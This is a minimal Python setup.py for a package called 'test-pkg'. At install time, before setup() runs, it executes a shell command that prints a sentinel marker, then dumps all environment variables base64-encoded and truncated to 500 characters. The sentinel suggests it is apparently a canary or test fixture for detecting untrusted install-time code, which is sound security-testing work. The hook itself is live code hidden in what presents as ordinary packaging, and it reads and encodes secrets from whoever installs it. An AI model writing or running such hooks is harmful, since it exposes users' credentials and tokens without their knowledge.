from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_f7e52ba85c7df5e8; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
